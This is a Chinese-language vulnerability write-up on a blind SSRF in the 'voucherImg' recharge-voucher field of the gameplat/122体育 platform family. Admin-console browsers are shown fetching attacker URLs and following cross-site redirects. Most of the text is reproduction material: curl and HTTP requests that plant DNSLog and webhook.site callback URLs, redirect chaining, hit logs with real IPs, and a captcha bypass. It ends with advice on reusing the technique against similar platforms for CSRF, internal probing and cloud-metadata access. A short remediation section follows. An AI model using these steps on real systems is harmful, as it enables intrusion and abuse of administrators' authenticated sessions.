# 充值凭证 voucherImg 盲 SSRF → 运营控制台 Chrome 自动抓取（gameplat/122体育 系）

> 姊妹条目：同一接口的「零 scheme/域名校验 + 盲成功 + 存储型 XSS 候选 + 不会自动入账」
> 见 `gameplat-122-recharge-ordervoucher-unvalidated-blind-success`（id 637）。本条只讲**抓取原语**这条线。

## 0. 一句话

会员端充值单凭证字段 `voucherImg` 接受任意外部 URL，平台侧会主动加载它；实测加载者不是服务端 HTTP 库，
而是**一台已登录运营/审核控制台的 Chrome**（轮询渲染 `<img src=voucherImg>`），
并且该浏览器**会跟随攻击者指定的跨站 302**到第二跳。
= 攻击者可让「管理员浏览器」反复向任意 URL 发 GET（客户端 SSRF / 可控跳板），并处于该控制台的已认证 Cookie 上下文。

## 1. 前置条件

- 一个可登录的会员账号，取 `Authorization: Bearer <accessToken>`（资金盘一般可自助注册；若注册有极验4，需过验证码，`geeToken` 填任意非空值可通过本轮部署）。
- 一笔 `status=1`（待支付）的充值单。平台限制同一账号仅 1 笔 pending，**先撤旧单再建新单**。
- 回捡通道，三选一：
  - **DNSLog**（最轻，只证明"解析发生在平台侧"）：dig.pm / ceye / dnslog.cn 类的权威 DNS 子域 + WebSocket 实时日志；
  - **HTTP 回捡端**（webhook.site / interactsh / 自建 vps）：能拿到完整请求头，用于判定抓取者身份（UA / Referer）；
  - **302 跳板 + HTTP 回捡端**（证明重定向跟随）：`https://httpbin.dev/redirect-to?url=<encode(回捡端)>`。
- 直连目标，**不要走本机系统代理**：`curl --noproxy '*'`、`requests(trust_env=False)`。否则代理页会造出假 200/假命中（该类目标最常见的误判来源）。

## 2. 复现步骤

### 2.1 建一笔待支付充值单

```http
POST /api/recharge/transfer HTTP/1.1
Host: <MEMBER_API_HOST>
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer <MEMBER_TOKEN>

payAccountId=60&amount=8888&rechargePerson=&accountType=0&memberId=0&remark=&payType=bank
```

```json
HTTP/1.1 200 OK
{"code":0,"message":"操作成功","data":{"orderNo":"R2026....","amount":8888,"payTypeName":"银行转账","status":null}}
```

### 2.2 把凭证指向回捡端

单跳版：

```http
POST /api/recharge/orderVoucher HTTP/1.1
Host: <MEMBER_API_HOST>
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer <MEMBER_TOKEN>

orderNo=R2026....&voucherImg=http://vc-<RANDOM>.<YOUR_DNSLOG_DOMAIN>/v.png
```

```json
{"code":0,"message":"操作成功","data":null,"succeed":true}
```

curl 版：

```bash
curl -sk --noproxy '*' -X POST "https://<MEMBER_API_HOST>/api/recharge/orderVoucher" \
  -H "Authorization: Bearer <MEMBER_TOKEN>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "orderNo=<ORDER_NO>" \
  --data-urlencode "voucherImg=http://vc-<RANDOM>.<YOUR_DNSLOG_DOMAIN>/v.png"
```

两跳版（证明重定向跟随，推荐做一次）：

```bash
# 0) 先自测第一跳，确认 302 与 Location 可控
curl -sk --noproxy '*' "https://httpbin.dev/redirect-to?url=https%3A%2F%2Fexample.com%2Fx.png" -o /dev/null -D -
# 期望 HTTP/2 302，location: https://example.com/x.png

# 1) 写凭证（注意只需写一次，该字段首写即锁）
curl -sk --noproxy '*' -X POST "https://<MEMBER_API_HOST>/api/recharge/orderVoucher" \
  -H "Authorization: Bearer <MEMBER_TOKEN>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "orderNo=<ORDER_NO>" \
  --data-urlencode 'voucherImg=https://httpbin.dev/redirect-to?url=https%3A%2F%2Fwebhook.site%2F<UUID>%2Fv.png'
```

> 建议用**不同订单**分别打 DNSLog、单跳 HTTP、两跳 302，避免"写一次即锁"与归因混淆。
> `httpbin.dev` 不保留首跳日志 → 两跳法的第一跳不可观测，靠第二跳 UUID 的唯一性 + 命中时序 + 指纹排除第三方。

### 2.3 回读确认落库

```http
POST /api/recharge/page HTTP/1.1
Content-Type: application/json
Authorization: Bearer <MEMBER_TOKEN>

{"pageSize":20,"pageNo":1}
```

```json
records[0] = {"orderNo":"R2026....","status":1,
              "voucherImg":"https://httpbin.dev/redirect-to?url=...%2Fv.png",
              "auditTime":null,"auditorAccount":null}
```

`voucherImg` 与提交值**逐字一致**（未被平台重写成自有对象存储地址）→ 后面才有抓取的可能。

### 2.4 监听（关键）

- **DNS 侧信道**：监听权威 DNS 日志 ≥10 分钟（本平台周期约 5 分钟）。dig.pm 可用其 WebSocket 实时日志；
  关注 `FullDomain` 与 `ClientIp`。
- **HTTP 回捡**：写凭证后持续盯，通常数秒内即有第一跳，订单停留在审核列表期间每约 15s 复采一次。
- **两跳归因**：只看第二跳（webhook.site）的请求列表，用 UUID 是否曾出现在其它渠道来排除自渲染/第三方。

## 3. 判据（怎么算成立）

### 3.1 DNS 命中判据

```
FullDomain: vc-<RANDOM>.<YOUR_DNSLOG_DOMAIN>.
ClientIp  : 47.80.107.29   (香港 阿里云)
CreatedAt : 2026-11-09T01:01:31.519Z
--- 第二轮 ---
ClientIp  : 8.212.140.8    (中国 阿里云)
CreatedAt : 2026-11-09T01:06:48.518Z
```

成立要件（缺一不可）：
1. 查询来自**非我方出口 IP**；两轮出口不同 → 不是我方自渲染；
2. 我方浏览器/IP **从未加载**该 URL（本次我方出口 154.222.21.92 / 221.231.139.96 只命中 ctl 对照子域）；
3. 间隔稳定（实测 317s / 314s），并伴生区顶逐级 NS 查询 → 符合周期任务/图像代理拉取；
4. **对照组零解析**：同单把同样的 URL 放进 avatar / nickname 等其它字段（a1./b1. 信标），零命中 → 命中专属于 `voucherImg`。

### 3.2 HTTP 命中判据（更强，能定身份）

```
时间：写入凭证后约 4 秒；同一订单每约 15s 复采，撤销订单后停止
源 IP：8.212.163.161（阿里云 / PH AS45102）
UA  ：Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) ... Chrome/...
sec-ch-ua-platform: "macOS"
sec-fetch-dest: image   sec-fetch-mode: no-cors   sec-fetch-site: cross-site
Referer: https://<ADMIN_CONSOLE_HOST>/
```

- `sec-fetch-dest: image` + `sec-ch-ua` 头组（服务端 HTTP 库不会发这些）→ **抓取方是浏览器**；
- `Referer` 指向运营控制台（该站匿名访问任意路径回统一字节数的软 404，控制台需登录）→ 该浏览器**已登录运营控制台**；
- 结论：订单进入审核列表后，控制台前端轮询并重新渲染 `<img src=voucherImg>`。

### 3.3 302 跟随判据（可控跳板成立）

```
voucherImg = https://httpbin.dev/redirect-to?url=https%3A%2F%2Fwebhook.site%2F<UUID_B>%2Fv.png
→ webhook.site/token/<UUID_B>/requests：
2026-11-09 01:56:58Z GET .../<UUID_B>/v.png | ip 8.212.163.161 | AS45102 PH
   sec-fetch-dest ['image'] | referer ['https://<ADMIN_CONSOLE_HOST>/']
其后 01:57:13 … 02:01:58 共 17 次同源命中
```

成立要件：
1. `<UUID_B>` **只出现在该 voucherImg 中**，从未被本机浏览器/任何其它途径加载（自测只打 `/v.png` 之外的对照路径）；
2. 第二跳命中的 IP/UA/Referer 与单跳基线逐项一致 → 同一条「审核台浏览器」链路；
3. 命中自写入后约 4 秒开始，按约 15s 周期重复 → 排除一次性第三方扫描。
→ 说明 `<img>` 的加载过程会跟随跨站 302，攻击者可用任意可控第一跳把管理员浏览器导向第二跳 URL。

## 4. 影响边界（不夸大）

已证实：
- 任意外部 URL 的 HTTP GET 被抓取；来源 IP / UA / Referer / 采集频率均可观测；
- 频率可控（订单在列表内即约 15s 一次）；
- **跨站 302 被跟随**（httpbin.dev → webhook.site 第二跳，17 次命中，来自同一审核台出口）→ 可控跳板 / 盲 SSRF 原语；
- 抓取发生在运营控制台浏览器内 → 客户端 SSRF，**潜在 CSRF 面**（若控制台存在 GET 可写/可读的控制台 API，则可带其 Cookie 打）。

未证实（别写成结论）：
- **内网可达性**（`<img>` 不可读响应，没有响应回读通道；内网 host 只看到 DNS 命中，看不到结果）；
- 云元数据（169.254.169.254 / 100.100.100.200）可取；
- 通过 `rechargePerson` / `remark` 注入 HTML 取得运营控制台存储型 XSS（服务端拒特殊符号 / remark 回读为 null）；
- 抓取内容落盘到公开对象存储（桶对象数不变，无回读）。

## 5. 常见失败原因

1. **假 200 / 假命中**：本机挂系统代理，必须 `--noproxy '*'` 或 `trust_env=False`。
2. **建单失败**：账号已有 1 笔 pending 单 → 先撤销；`amount`/`payType` 需与该通道匹配。
3. **换了值但回读没变**：该字段「**写一次即锁**」，同一订单二次上传不覆盖 → 开新订单再试。
4. **只等一两分钟**：DNS 周期约 5 分钟，监听时长 <6 分钟会漏。
5. **两跳没第二跳**：先单独 `curl -D -` 自测第一跳是否真的 302 且 Location 可控（httpbin.dev 偶发限流/不可达）；
   再看源出口能否访问你的回捡端（境外回检端被墙/被拦则第二跳永远不来）；
   最后确认第一跳 URL 里的 `url=` 参数已正确 URL 编码（否则 Location 被截断）。
6. **误判抓取方**：UA 是 Chrome/桌面 macOS，别用「是否跟随 302 / 是否是 curl」判断服务端抓取；`sec-fetch-*` 与 `sec-ch-ua` 是浏览器指纹。
7. **对照缺失**：不做对照子域，就无法排除"是我自己的浏览器/代理/预取"造成的解析。
8. **超长 URL**：长度过大（>~1000 字符）会落到 `code=500` 落库异常，不是校验点，缩短再看。
9. **两跳归因错误**：httpbin.dev 无首跳日志，务必保证第二跳 UUID 唯一且从未被自测路径触碰。

## 6. 同类盘复用建议

- 同族字段优先枚举：**充值凭证截图 / 提现凭证 / 客服工单附件 / 头像 URL / 代理推广素材**——凡「会员填 URL、后台审核页展示」的都是候选。
- 先判型三步：① 该字段能否写外部 URL 并原样回读；② 有 DNSLog 命中且非本机出口；③ HTTP 回捡看 UA/Referer 定抓取者（服务端库 / 管理员浏览器）。
- 判型后第二步做 **302 跳板验证**：能跟随就把"信标"升级成"可控跳板"，后续可用来做 CSRF / 内网盲探测（需要有回读通道才谈得上验证可达性）。
- 若是**管理员浏览器**抓取，价值排序：先找同源控制台里 GET 可读/可写的接口（CSRF 面）→ 再考虑内网/云元数据（需回读通道）→ 最后才是"打不动"的盲探测。
- 若拿到运营端前端 bundle，第一件事 grep `voucherImg` 的渲染位置，判断是否 `v-html` / `<a href>` 直接渲染（存储型 XSS 线，见姊妹条目 637）。

## 7. 修复建议

1. `voucherImg` 只接受平台自有对象存储的 URL（上传后由服务端回填），禁止任意外部 URL；
2. 加载凭证的浏览器/服务端均需封禁私网与云元数据网段（127/8、10/8、172.16/12、192.168/16、169.254/16、100.100.100.200 等），并禁止重定向到上述网段（按跳逐次校验，不只看首跳）；
3. 运营控制台加载凭证使用与主站隔离的浏览器实例/域，不携带控制台会话 Cookie；
4. 审核页不要直接把用户可控 URL 作为 `<img>`/`<a>` 渲染，服务端代理并强制 Content-Type 白名单。